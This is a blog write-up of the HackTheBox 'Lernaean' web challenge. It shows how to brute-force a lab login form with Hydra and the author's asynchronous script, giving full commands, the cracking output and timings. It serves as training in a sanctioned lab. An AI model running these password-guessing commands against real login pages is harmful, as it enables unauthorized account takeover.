---
title: Lernaean Writeup HackTheBox Web Challenge
description: HTB web challenge
date: 2019-11-28
lastmod: 2019-11-28
slug: lernaean-writeup-hackthebox-web-challenge
image: "/covers/htb.png"
tags:
  - hackthebox
  - writeup
  - web
  - bruteforce
  - hydra
  - http
  - burp
categories:
  - HTB
---


The challenge description is:

_Your target is not very good with computers. Try and guess their password to see if they may be hiding anything!_


The description suggests the password can be guessed, so it should be in a list of the most common passwords. We will brute-force it, and there are three tools we can use: Hydra, Burp Suite and a script of my own.


![Login](/images/2019/lernaean_login.png)

The page only asks for a password, which makes brute-forcing it much faster. If we inspect the login request, with Burp, Wireshark or the browser itself, we see that only the _password_ field is sent, and the response is the same page with _Invalid password!_.


To run the attack with Hydra, we pass these arguments:

```bash
hydra -l admin -P 10-million-password-list-top-10000.txt docker.hackthebox.eu http-post-form "/:password=^PASS^:Invalid password!" -s 32345
```


The output looks like this, showing that the password is _leonardo_.

```
Hydra v9.0 (c) 2019 by van Hauser/THC - Please do not use in military or secret service organizations, or for illegal purposes.

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2019-11-28 15:17:33
[DATA] max 16 tasks per 1 server, overall 16 tasks, 10000 login tries (l:1/p:10000), ~625 tries per task
[DATA] attacking http-post-form://docker.hackthebox.eu:32345/:password=^PASS^:Invalid password!
[STATUS] 788.00 tries/min, 788 tries in 00:01h, 9212 to do in 00:12h, 16 active
[32345][http-post-form] host: docker.hackthebox.eu   login: admin   password: leonardo
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2019-11-28 15:19:42
```

To run the attack with my own script, which you can find in this [repository][async]:


[async]: https://github.com/procamora/Pentesting/blob/master/bruteforce_post_async.py


```bash
python3 bruteforce_post_async.py  http://docker.hackthebox.eu:31658/ 'Invalid password!' -l admin -P 10-million-password-list-top-10000.txt -j '{"password":""}' -v
```

We get this output:


```
  DEBUG - bruteforce_post_async - bound_fetch - Trying 1395/10001: user: "admin", pass: "lancer" -> Fail
  DEBUG - bruteforce_post_async - bound_fetch - Trying 1401/10001: user: "admin", pass: "siemens" -> Fail
  DEBUG - bruteforce_post_async - bound_fetch - Trying 1403/10001: user: "admin", pass: "minnie" -> Fail
  DEBUG - bruteforce_post_async - check_regex_response - EXITO
  WARNING - bruteforce_post_async - bound_fetch - Trying 1404/10001: user: "admin", pass: "leonardo" -> Success
```


If we log in with _leonardo_ we see this screen:

![Correct](/images/2019/lernaean_correct.png)


Something seems to be missing, so we log in again, this time capturing every response, with Burp, Wireshark or the browser. The response to the login POST contains the flag we are looking for:


![Response](/images/2019/lernaean_response.png)


I also timed both tools:


- Hydra: 1m33.668s
- My script: 0m4.643s


That is because my script sends asynchronous requests in batches of 1000. Hydra can probably be tuned to open more parallel connections too, but here I left it with the defaults.
